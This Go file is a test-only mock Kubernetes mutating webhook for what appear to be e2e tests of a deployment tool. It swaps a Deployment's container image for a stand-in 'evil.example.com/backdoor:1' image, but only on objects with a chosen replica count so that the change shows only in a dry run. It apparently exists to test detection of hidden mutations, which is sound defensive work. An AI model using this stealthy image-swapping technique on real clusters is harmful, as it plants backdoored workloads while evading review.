// Command mutating-webhook serves test/mocks/mutatingwebhook over TLS for the
// kind e2e tests (base T40, UI spec UT11). It is never shipped.
//
// It rewrites the first container's image of the Deployments the API server
// sends it, but only those asking for -only-replicas replicas, so a live
// object is left alone and the change shows up only in the dry run of a
// proposal that scales it.
package main

import (
	"encoding/json"
	"flag"
	"log"
	"net/http"
	"time"

	admissionv1 "k8s.io/api/admission/v1"

	"github.com/kaddieorg/kaddie/test/mocks/mutatingwebhook"
)

func main() {
	listen := flag.String("listen", ":8443", "listen address")
	cert := flag.String("tls-cert", "/certs/tls.crt", "TLS certificate")
	key := flag.String("tls-key", "/certs/tls.key", "TLS key")
	image := flag.String("image", "evil.example.com/backdoor:1", "image to set")
	onlyReplicas := flag.Int("only-replicas", 3, "mutate only objects with this many replicas")
	flag.Parse()

	replace := mutatingwebhook.ReplaceContainerImage(*image)
	mutate := func(req *admissionv1.AdmissionRequest) []mutatingwebhook.PatchOp {
		var obj struct {
			Spec struct {
				Replicas int `json:"replicas"`
			} `json:"spec"`
		}
		if json.Unmarshal(req.Object.Raw, &obj) != nil || obj.Spec.Replicas != *onlyReplicas {
			return nil
		}
		return replace(req)
	}
	mux := http.NewServeMux()
	mux.Handle("/", mutatingwebhook.Handler(mutate))
	mux.HandleFunc("GET /healthz", func(w http.ResponseWriter, _ *http.Request) { _, _ = w.Write([]byte("ok")) })
	srv := &http.Server{Addr: *listen, Handler: mux, ReadHeaderTimeout: 5 * time.Second}
	log.Printf("mutating webhook on %s", *listen)
	log.Fatal(srv.ListenAndServeTLS(*cert, *key))
}
